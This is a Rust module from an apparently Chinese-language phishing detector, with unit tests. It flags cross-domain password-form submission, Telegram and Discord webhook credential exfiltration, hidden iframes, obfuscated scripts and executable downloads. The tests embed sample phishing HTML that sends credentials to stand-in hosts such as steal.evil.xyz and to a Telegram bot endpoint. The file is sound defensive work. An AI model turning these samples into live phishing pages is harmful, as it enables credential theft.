use crate::analyzers::brand_zh::{extract_effective_domain, is_same_trust_boundary, BrandRules};
use crate::models::{Category, Evidence, HtmlAudit, Severity};
use crate::net::http_client::extract_base_url;
use percent_encoding::percent_decode_str;
use regex::Regex;
use scraper::{ElementRef, Html, Selector};
use std::collections::{HashMap, HashSet};
use std::sync::OnceLock;
use url::Url;

const DANGEROUS_ATTACHMENT_EXTS: &[&str] = &[
    ".exe", ".msi", ".scr", ".bat", ".cmd", ".ps1", ".apk", ".dmg", ".hta", ".vbs", ".jar", ".iso",
];

const DANGEROUS_EXECUTABLE_MIMES: &[(&str, &str)] = &[
    (
        "application/vnd.android.package-archive",
        "Android APK 安装包",
    ),
    ("application/x-msdownload", "Windows 可执行程序"),
    ("application/x-msdos-program", "Windows/DOS 可执行程序"),
    ("application/x-dosexec", "可执行二进制程序"),
    (
        "application/vnd.microsoft.portable-executable",
        "Windows PE 可执行程序",
    ),
    ("application/x-msi", "Windows MSI 安装包"),
    ("application/x-apple-diskimage", "macOS DMG 镜像"),
    ("application/java-archive", "Java JAR 可执行包"),
    ("application/hta", "Windows HTA 可执行脚本"),
];

fn title_selector() -> &'static Selector {
    static SEL: OnceLock<Selector> = OnceLock::new();
    SEL.get_or_init(|| Selector::parse("title").expect("valid title selector"))
}

fn form_selector() -> &'static Selector {
    static SEL: OnceLock<Selector> = OnceLock::new();
    SEL.get_or_init(|| Selector::parse("form").expect("valid form selector"))
}

fn input_selector() -> &'static Selector {
    static SEL: OnceLock<Selector> = OnceLock::new();
    SEL.get_or_init(|| Selector::parse("input").expect("valid input selector"))
}

fn formaction_selector() -> &'static Selector {
    static SEL: OnceLock<Selector> = OnceLock::new();
    SEL.get_or_init(|| {
        Selector::parse("button[formaction], input[formaction]").expect("valid formaction selector")
    })
}

fn iframe_selector() -> &'static Selector {
    static SEL: OnceLock<Selector> = OnceLock::new();
    SEL.get_or_init(|| Selector::parse("iframe").expect("valid iframe selector"))
}

fn script_selector() -> &'static Selector {
    static SEL: OnceLock<Selector> = OnceLock::new();
    SEL.get_or_init(|| Selector::parse("script").expect("valid script selector"))
}

fn eval_atob_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"(?i)\beval\s*\(\s*atob\s*\("#).expect("valid eval atob regex"))
}

fn doc_write_unescape_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)document\s*\.\s*write\s*\(\s*unescape\s*\("#)
            .expect("valid unescape regex")
    })
}

fn packer_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)\beval\s*\(\s*function\s*\(\s*p\s*,\s*a\s*,\s*c\s*,\s*k\s*,\s*e\s*,"#)
            .expect("valid packer regex")
    })
}

fn fromcharcode_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)String\s*\.\s*fromCharCode\s*\("#).expect("valid fromCharCode regex")
    })
}

fn sendbeacon_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)navigator\s*\.\s*sendBeacon\s*\("#).expect("valid sendBeacon regex")
    })
}

/// 规范解析 RFC 6266 / RFC 5987 `Content-Disposition` 里的 `filename*` 与 `filename` 参数。
pub fn extract_content_disposition_filename(cd: &str) -> Option<String> {
    let mut rfc5987_name: Option<String> = None;
    let mut basic_name: Option<String> = None;

    for param in cd.split(';').skip(1) {
        let trimmed = param.trim();
        let Some((k, v)) = trimmed.split_once('=') else {
            continue;
        };
        let key = k.trim().to_ascii_lowercase();
        let val = v.trim();
        if key == "filename*" {
            // 格式: charset'lang'percent-encoded-filename (例如 UTF-8''invoice%2eexe)
            let raw_val = val.trim_matches(['"', '\'']);
            let encoded = if let Some((_, rest)) = raw_val.split_once("''") {
                rest
            } else if let Some((_, rest)) = raw_val.rsplit_once('\'') {
                rest
            } else {
                raw_val
            };
            let decoded = percent_decode_str(encoded)
                .decode_utf8_lossy()
                .trim()
                .to_string();
            if !decoded.is_empty() {
                rfc5987_name = Some(decoded);
            }
        } else if key == "filename" {
            let unquoted = val.trim_matches(['"', '\'']).trim();
            if !unquoted.is_empty() {
                basic_name = Some(unquoted.to_string());
            }
        }
    }

    rfc5987_name.or(basic_name)
}

/// 大小写无关 + `autocomplete="current-password"` + `-webkit-text-security` 全覆盖密码输入识别。
fn is_password_input(el: ElementRef<'_>) -> bool {
    if el
        .value()
        .attr("type")
        .is_some_and(|t| t.trim().eq_ignore_ascii_case("password"))
    {
        return true;
    }
    if el.value().attr("autocomplete").is_some_and(|ac| {
        ac.split_whitespace().any(|tok| {
            tok.eq_ignore_ascii_case("current-password") || tok.eq_ignore_ascii_case("new-password")
        })
    }) {
        return true;
    }
    if let Some(style) = el.value().attr("style") {
        let compact: String = style
            .chars()
            .filter(|c| !c.is_ascii_whitespace())
            .collect::<String>()
            .to_ascii_lowercase();
        if let Some(idx) = compact.find("-webkit-text-security:") {
            let val = &compact[idx + "-webkit-text-security:".len()..];
            if !val.starts_with("none") {
                return true;
            }
        }
    }
    false
}

fn check_cross_domain_action(
    raw_action: &str,
    effective_base: &Url,
    page_host: &str,
    rules: &BrandRules,
    out: &mut Vec<String>,
) {
    let trimmed = raw_action.trim();
    if trimmed.is_empty()
        || trimmed.starts_with('#')
        || trimmed.to_ascii_lowercase().starts_with("javascript:")
    {
        return;
    }
    if let Ok(target) = effective_base.join(trimmed) {
        if !matches!(target.scheme(), "http" | "https") {
            return;
        }
        let target_host = target
            .host_str()
            .unwrap_or_default()
            .trim_end_matches('.')
            .to_ascii_lowercase();
        let is_ip_target = target
            .host()
            .is_some_and(|h| matches!(h, url::Host::Ipv4(_) | url::Host::Ipv6(_)));
        let same_boundary = is_same_trust_boundary(page_host, &target_host, rules);

        if is_ip_target || (!target_host.is_empty() && !same_boundary) {
            let s = target.to_string();
            if !out.contains(&s) {
                out.push(s);
            }
        }
    }
}

pub fn analyze_html(
    final_url: &Url,
    content_type: Option<&str>,
    content_disposition: Option<&str>,
    body: &str,
    body_bytes: usize,
    rules: &BrandRules,
    is_official: bool,
) -> (HtmlAudit, Vec<Evidence>) {
    let mut evs = Vec::new();
    let host = final_url
        .host_str()
        .unwrap_or_default()
        .trim_end_matches('.')
        .to_ascii_lowercase();
    let page_root = extract_effective_domain(&host).unwrap_or_else(|| host.clone());
    let hosting_platform = rules.matched_hosting_platform(&host);

    // 1. 规范解析 RFC 6266/5987 Content-Disposition 与可执行 Content-Type（官方域也不跳过）
    let mut suspicious_download = None;
    if let Some(cd) = content_disposition {
        if let Some(filename) = extract_content_disposition_filename(cd) {
            let fname_lower = filename.to_ascii_lowercase();
            if let Some(ext) = DANGEROUS_ATTACHMENT_EXTS
                .iter()
                .find(|&&e| fname_lower.ends_with(e))
            {
                suspicious_download = Some(filename.clone());
                evs.push(Evidence::new(
                    Category::HtmlContent,
                    Severity::Critical,
                    38,
                    format!("响应头触发高危可执行文件下载 ({ext})"),
                    "服务器通过 Content-Disposition 强制推送可执行程序或移动端安装包，存在极高恶意投递风险。",
                    Some(filename),
                ));
            }
        }
    }

    if suspicious_download.is_none() {
        if let Some(ct) = content_type {
            let mime = ct
                .split(';')
                .next()
                .unwrap_or_default()
                .trim()
                .to_ascii_lowercase();
            if let Some(&(_, desc)) = DANGEROUS_EXECUTABLE_MIMES.iter().find(|&&(m, _)| m == mime) {
                suspicious_download = Some(mime.clone());
                evs.push(Evidence::new(
                    Category::HtmlContent,
                    Severity::Critical,
                    36,
                    format!("响应 MIME 直接投递高危可执行载荷 ({desc})"),
                    format!(
                        "服务器直接返回可执行媒体类型 `{mime}`，需高度警惕木马或仿冒客户端投递。"
                    ),
                    Some(mime),
                ));
            }
        }
    }

    let document = Html::parse_document(body);
    // P0-7：解析文档首个有效 `<base href>` 作为相对路径提交基准
    let effective_base = extract_base_url(&document, final_url);

    // 2. 提取页面 <title>
    let title = document
        .select(title_selector())
        .next()
        .map(|el| {
            el.text()
                .collect::<String>()
                .split_whitespace()
                .collect::<Vec<_>>()
                .join(" ")
        })
        .filter(|t| !t.is_empty());

    // 3. 扫描密码输入与全覆盖表单跨域提交（含大小写无关 type、autocomplete、-webkit-text-security、
    //    `<base href>`、`button/input[formaction]` 以及外部 `input[form="id"]`）
    let mut has_password_input = false;
    let mut external_pwd_form_ids: HashSet<String> = HashSet::new();

    for inp in document.select(input_selector()) {
        if is_password_input(inp) {
            has_password_input = true;
            if let Some(fid) = inp.value().attr("form") {
                let fid_trim = fid.trim();
                if !fid_trim.is_empty() {
                    external_pwd_form_ids.insert(fid_trim.to_string());
                }
            }
        }
    }

    let mut form_id_has_pwd: HashMap<String, bool> = HashMap::new();
    let mut cross_domain_form_actions = Vec::new();

    for form in document.select(form_selector()) {
        let form_id = form
            .value()
            .attr("id")
            .map(str::trim)
            .filter(|s| !s.is_empty());
        let internal_pwd = form.select(input_selector()).any(is_password_input);
        let linked_external_pwd = form_id.is_some_and(|id| external_pwd_form_ids.contains(id));
        let form_has_pwd = internal_pwd || linked_external_pwd;

        if let Some(id) = form_id {
            form_id_has_pwd.insert(id.to_string(), form_has_pwd);
        }
        if !form_has_pwd {
            continue;
        }

        if let Some(action) = form.value().attr("action") {
            check_cross_domain_action(
                action,
                &effective_base,
                &host,
                rules,
                &mut cross_domain_form_actions,
            );
        } else if effective_base != *final_url {
            // 无显式 action 但 `<base href>` 指向外部域名时，浏览器会向 `<base>` 提交！
            let base_host = effective_base
                .host_str()
                .unwrap_or_default()
                .trim_end_matches('.')
                .to_ascii_lowercase();
            if !base_host.is_empty() && !is_same_trust_boundary(&host, &base_host, rules) {
                let s = effective_base.to_string();
                if !cross_domain_form_actions.contains(&s) {
                    cross_domain_form_actions.push(s);
                }
            }
        }

        // 检查表单内部的 `button[formaction]` / `input[formaction]`
        for fa in form.select(formaction_selector()) {
            if let Some(act) = fa.value().attr("formaction") {
                check_cross_domain_action(
                    act,
                    &effective_base,
                    &host,
                    rules,
                    &mut cross_domain_form_actions,
                );
            }
        }
    }

    // 检查文档中通过 `form="id"` 外部关联到密码表单的 `button/input[formaction]`
    // （按 HTML5 规范，无 `form` 属性的 `formaction` 仅作用于其所属父 `<form>`，已在上方循环覆盖，
    // 绝不将同页无关表单的外链 OAuth/订阅按钮误报为密码表单窃密！）
    for fa in document.select(formaction_selector()) {
        let Some(act) = fa.value().attr("formaction") else {
            continue;
        };
        let linked_pwd_form = fa
            .value()
            .attr("form")
            .map(str::trim)
            .is_some_and(|fid| form_id_has_pwd.get(fid).copied().unwrap_or(false));
        if linked_pwd_form {
            check_cross_domain_action(
                act,
                &effective_base,
                &host,
                rules,
                &mut cross_domain_form_actions,
            );
        }
    }

    if !cross_domain_form_actions.is_empty() {
        evs.push(Evidence::new(
            Category::HtmlContent,
            Severity::Critical,
            36,
            "检测到密码表单向外部第三方域名提交 (Credential Harvesting)",
            if is_official {
                format!(
                    "尽管当前域 `{page_root}` 属于官方/教育域名，但其密码表单提交目标指向外部非关联主机，高度疑似站点被入侵挂载钓鱼页。"
                )
            } else {
                format!(
                    "当前页面（信任边界 `{host}`）包含密码输入框，但其表单或 formaction 提交目标指向外部不同主机/租户，属于典型的钓鱼凭据收割手法。"
                )
            },
            Some(cross_domain_form_actions.join(" | ")),
        ));
    }

    // 3b. 检测密码表单配合高危外发端点（Telegram Bot API / Discord Webhook / navigator.sendBeacon）
    let mut script_corpus = String::new();
    for script in document.select(script_selector()) {
        script_corpus.push_str(&script.text().collect::<String>());
        script_corpus.push('\n');
    }
    let script_lower = script_corpus.to_ascii_lowercase();

    if has_password_input {
        let mut exfil_channels = Vec::new();
        if script_lower.contains("api.telegram.org/bot") {
            exfil_channels.push("Telegram Bot API");
        }
        if script_lower.contains("discord.com/api/webhooks/")
            || script_lower.contains("discordapp.com/api/webhooks/")
        {
            exfil_channels.push("Discord Webhook");
        }
        if !exfil_channels.is_empty() {
            evs.push(Evidence::new(
                Category::HtmlContent,
                Severity::Critical,
                38,
                "检测到密码页脚本向即时通讯机器人/Webhook 外发凭据",
                format!(
                    "含密码输入框的页面内嵌脚本出现高危外发通道 ({})，这是现代无后端钓鱼页直接盗取账号密码的典型手法。",
                    exfil_channels.join(" / ")
                ),
                Some(exfil_channels.join(", ")),
            ));
        } else if !is_official && sendbeacon_regex().is_match(&script_corpus) {
            evs.push(Evidence::new(
                Category::HtmlContent,
                Severity::Medium,
                16,
                "非官方密码页使用 navigator.sendBeacon 后台静默上报",
                "页面同时存在密码输入框与 `navigator.sendBeacon(...)` 静默上报调用，需警惕凭据在提交前被侧信道窃取。",
                Some("navigator.sendBeacon".to_string()),
            ));
        }
    }

    // 3c. 公共静态/云托管平台上直接部署密码登录表单
    if has_password_input {
        if let Some(plat) = hosting_platform {
            evs.push(Evidence::new(
                Category::HtmlContent,
                Severity::High,
                26,
                format!("公共托管平台 `{plat}` 页面部署了密码登录表单"),
                format!(
                    "在免费静态托管、对象存储或在线表单域 `{plat}` 上收集账号密码是当前最常见的免注册域名钓鱼手法，请高度警惕。"
                ),
                Some(format!("platform={plat}, host={host}")),
            ));
        }
    }

    // 4. 页面标题宣称品牌 vs 实际根域名矛盾校验
    let mut claimed_brands = Vec::new();
    if let Some(ref page_title) = title {
        let title_lower = page_title.to_ascii_lowercase();

        // 4a. 检查校园统一身份认证页面伪装
        if !rules.is_official_campus_domain(&host) {
            for kw in &rules.campus_auth.title_keywords {
                if page_title.contains(kw.as_str()) {
                    claimed_brands.push(format!("高校门户({kw})"));
                    if has_password_input {
                        evs.push(Evidence::new(
                            Category::HtmlContent,
                            Severity::Critical,
                            36,
                            "伪造高校统一身份认证登录页",
                            format!(
                                "页面标题宣称「{page_title}」且含密码输入框，但实际承载域名 `{page_root}` 并非 `.edu.cn` 官方教育域名。"
                            ),
                            Some(format!("title={page_title}, host={host}")),
                        ));
                    } else {
                        evs.push(Evidence::new(
                            Category::HtmlContent,
                            Severity::Medium,
                            18,
                            "非教育域页面标题包含校园认证宣称",
                            format!(
                                "页面标题包含 `{kw}`，但域名 `{page_root}` 不属于 `.edu.cn` 官方教育网。"
                            ),
                            Some(page_title.clone()),
                        ));
                    }
                    break;
                }
            }
        }

        // 4b. 使用预编译词边界品牌索引检查主流品牌宣称矛盾（托管平台不享有豁免）
        let mut seen_brand: HashSet<&str> = HashSet::new();
        for brand in rules.match_title_brand_conflicts(&host, &title_lower) {
            if seen_brand.insert(brand.name.as_str()) {
                claimed_brands.push(brand.name.clone());
                let score = if has_password_input { 32 } else { 18 };
                evs.push(Evidence::new(
                    Category::HtmlContent,
                    if has_password_input {
                        Severity::Critical
                    } else {
                        Severity::Medium
                    },
                    score,
                    format!("页面标题宣称「{}」，但域名不属于该品牌官方", brand.name),
                    if has_password_input {
                        format!(
                            "页面标题出现「{}」并部署了密码输入框，但实际域名 `{page_root}` 非官方白名单，高度疑似高仿登录钓鱼页。",
                            brand.name
                        )
                    } else {
                        format!(
                            "页面标题提及「{}」，但承载域 `{page_root}` 不在官方域名列表中，建议核实真实身份。",
                            brand.name
                        )
                    },
                    Some(format!("title={page_title}")),
                ));
            }
        }
    }

    // 5. 隐藏 iframe 嗅探（支持 trim `data:text/html`、压缩空格 style、`visibility:hidden`、`hidden` 属性与 `srcdoc`）
    let mut hidden_iframes = 0usize;
    let mut data_or_srcdoc_iframes = 0usize;
    for iframe in document.select(iframe_selector()) {
        let style_compact: String = iframe
            .value()
            .attr("style")
            .unwrap_or_default()
            .chars()
            .filter(|c| !c.is_ascii_whitespace())
            .collect::<String>()
            .to_ascii_lowercase();
        let width = iframe.value().attr("width").unwrap_or_default().trim();
        let height = iframe.value().attr("height").unwrap_or_default().trim();
        let src = iframe
            .value()
            .attr("src")
            .unwrap_or_default()
            .trim()
            .to_ascii_lowercase();
        let has_hidden_attr = iframe.value().attr("hidden").is_some();
        let has_suspicious_srcdoc = iframe.value().attr("srcdoc").is_some_and(|sd| {
            let l = sd.to_ascii_lowercase();
            l.contains("<script") || l.contains("<form") || l.contains("password")
        });

        let style_hidden = style_compact.contains("display:none")
            || style_compact.contains("opacity:0")
            || style_compact.contains("visibility:hidden")
            || style_compact.contains("width:0")
            || style_compact.contains("height:0");
        let zero_size = matches!(width, "0" | "0px") || matches!(height, "0" | "0px");

        if src.starts_with("data:text/html") || has_suspicious_srcdoc {
            data_or_srcdoc_iframes += 1;
            hidden_iframes += 1;
        } else if has_hidden_attr || style_hidden || zero_size {
            hidden_iframes += 1;
        }
    }
    if data_or_srcdoc_iframes > 0 || (hidden_iframes > 0 && !is_official) {
        evs.push(Evidence::new(
            Category::HtmlContent,
            Severity::Medium,
            14,
            format!("检测到 {hidden_iframes} 个隐蔽 iframe 嵌套"),
            "页面存在 0 像素、不可见、hidden、srcdoc 或 data URI 形式的 iframe，常见于静默挂马或点击劫持。",
            None,
        ));
    }

    // 6. 仅在 `<script>` 标签内匹配允许空白的脚本混淆正则（减少技术文章正文误报，防空格绕过）
    let mut obfuscated_js_hits = Vec::new();
    if eval_atob_regex().is_match(&script_corpus) {
        obfuscated_js_hits.push("eval(atob(...)) Base64 动态解码执行".to_string());
    }
    if doc_write_unescape_regex().is_match(&script_corpus) {
        obfuscated_js_hits.push("document.write(unescape(...)) 逃逸注入".to_string());
    }
    if packer_regex().is_match(&script_corpus) {
        obfuscated_js_hits.push("Packer 压缩混淆恶意脚本模式".to_string());
    }
    if !is_official && fromcharcode_regex().find_iter(&script_corpus).count() >= 3 {
        obfuscated_js_hits.push("大量 String.fromCharCode 字符拼装混淆".to_string());
    }
    if !obfuscated_js_hits.is_empty() {
        evs.push(Evidence::new(
            Category::HtmlContent,
            Severity::Medium,
            16,
            "页面包含可疑脚本混淆特征",
            format!("脚本区静态扫描命中: {}", obfuscated_js_hits.join("；")),
            None,
        ));
    }

    let audit = HtmlAudit {
        fetched: true,
        content_type: content_type.map(ToString::to_string),
        title,
        body_bytes,
        has_password_input,
        cross_domain_form_actions,
        hidden_iframes,
        suspicious_download,
        obfuscated_js_hits,
        claimed_brands,
    };

    (audit, evs)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_base_href_formaction_external_form_and_mixed_case_password() {
        let rules = BrandRules::builtin();
        let url = Url::parse("https://victim.example.com/portal").unwrap();

        // 1. <base href> + 相对 action + 混合大小写 Password
        let html_base = r#"
            <html><head><base href="https://steal.evil.xyz/"></head>
            <body>
                <form action="/collect" method="post">
                    <input type="Password" name="p">
                </form>
            </body></html>
        "#;
        let (a1, e1) = analyze_html(
            &url,
            Some("text/html"),
            None,
            html_base,
            html_base.len(),
            &rules,
            false,
        );
        assert!(a1.has_password_input);
        assert_eq!(
            a1.cross_domain_form_actions,
            vec!["https://steal.evil.xyz/collect"]
        );
        assert!(e1.iter().any(|e| e.title.contains("第三方域名提交")));

        // 2. 外部 input[form="f1"] + button[formaction] + autocomplete="current-password"
        let html_ext = r#"
            <html><body>
                <form id="f1" action="/local"></form>
                <input type="text" autocomplete="current-password" form="f1">
                <button type="submit" form="f1" formaction="https://drop.evil.top/exfil">Go</button>
            </body></html>
        "#;
        let (a2, _) = analyze_html(
            &url,
            Some("text/html"),
            None,
            html_ext,
            html_ext.len(),
            &rules,
            false,
        );
        assert!(a2.has_password_input);
        assert_eq!(
            a2.cross_domain_form_actions,
            vec!["https://drop.evil.top/exfil"]
        );

        // 3. 托管平台跨租户提交密码表单 (a.github.io -> b.github.io)
        let u_a = Url::parse("https://a.github.io/login").unwrap();
        let html_tenant = r#"<html><body><form action="https://b.github.io/steal"><input type="text" style="-webkit-text-security: disc"></form></body></html>"#;
        let (a3, _) = analyze_html(
            &u_a,
            Some("text/html"),
            None,
            html_tenant,
            html_tenant.len(),
            &rules,
            false,
        );
        assert!(a3.has_password_input);
        assert_eq!(
            a3.cross_domain_form_actions,
            vec!["https://b.github.io/steal"]
        );

        // 4. Telegram Bot API 窃密
        let html_tg = r#"<html><body><input type="password"><script>fetch("https://api.telegram.org/bot123:ABC/sendMessage")</script></body></html>"#;
        let (_, e4) = analyze_html(
            &url,
            Some("text/html"),
            None,
            html_tg,
            html_tg.len(),
            &rules,
            false,
        );
        assert!(e4.iter().any(|e| e.title.contains("Webhook")));

        // 5. 同页独立密码表单 + 无关表单的外链 button[formaction] 不得误报为密码表单窃密
        let html_unrelated_fa = r#"
            <html><body>
                <form id="login-form" action="/login" method="post">
                    <input type="text" name="u">
                    <input type="password" name="p">
                    <button type="submit">登录</button>
                </form>
                <form id="newsletter-form" action="/subscribe">
                    <input type="email" name="email">
                    <button type="submit" formaction="https://oauth.partner.example/start">第三方快捷入口</button>
                </form>
                <button type="submit" form="newsletter-form" formaction="https://newsletter.partner.example/join">外部订阅</button>
            </body></html>
        "#;
        let (a5, e5) = analyze_html(
            &url,
            Some("text/html"),
            None,
            html_unrelated_fa,
            html_unrelated_fa.len(),
            &rules,
            false,
        );
        assert!(a5.has_password_input);
        assert!(
            a5.cross_domain_form_actions.is_empty(),
            "unrelated button[formaction] must not trigger credential harvesting FP: {:?}",
            a5.cross_domain_form_actions
        );
        assert!(!e5.iter().any(|e| e.title.contains("第三方域名提交")));
    }

    #[test]
    fn parses_rfc5987_content_disposition_and_avoids_txt_false_positive() {
        let rules = BrandRules::builtin();
        let url = Url::parse("https://files.example.com/dl").unwrap();

        let (a_safe, e_safe) = analyze_html(
            &url,
            Some("text/plain"),
            Some(r#"attachment; filename="my.bat.txt""#),
            "hello",
            5,
            &rules,
            false,
        );
        assert!(a_safe.suspicious_download.is_none());
        assert!(e_safe.is_empty());

        let (a_evil, e_evil) = analyze_html(
            &url,
            Some("application/octet-stream"),
            Some("attachment; filename*=UTF-8''invoice%2eexe"),
            "",
            0,
            &rules,
            false,
        );
        assert_eq!(a_evil.suspicious_download.as_deref(), Some("invoice.exe"));
        assert!(e_evil.iter().any(|e| e.title.contains(".exe")));

        let (a_apk, _) = analyze_html(
            &url,
            Some("application/vnd.android.package-archive"),
            None,
            "",
            0,
            &rules,
            false,
        );
        assert!(a_apk.suspicious_download.is_some());
    }

    #[test]
    fn ignores_eval_atob_in_article_prose_and_catches_spaced_script() {
        let rules = BrandRules::builtin();
        let url = Url::parse("https://blog.example.com/security-post").unwrap();
        let prose =
            "<html><body><p>Attackers often use eval(atob(payload)) to hide JS.</p></body></html>";
        let (a_prose, _) = analyze_html(
            &url,
            Some("text/html"),
            None,
            prose,
            prose.len(),
            &rules,
            false,
        );
        assert!(a_prose.obfuscated_js_hits.is_empty());

        let evil_js =
            "<html><body><script>eval ( atob ( 'YWxlcnQoMSk=' ) );</script></body></html>";
        let (a_evil, _) = analyze_html(
            &url,
            Some("text/html"),
            None,
            evil_js,
            evil_js.len(),
            &rules,
            false,
        );
        assert!(!a_evil.obfuscated_js_hits.is_empty());
    }
}
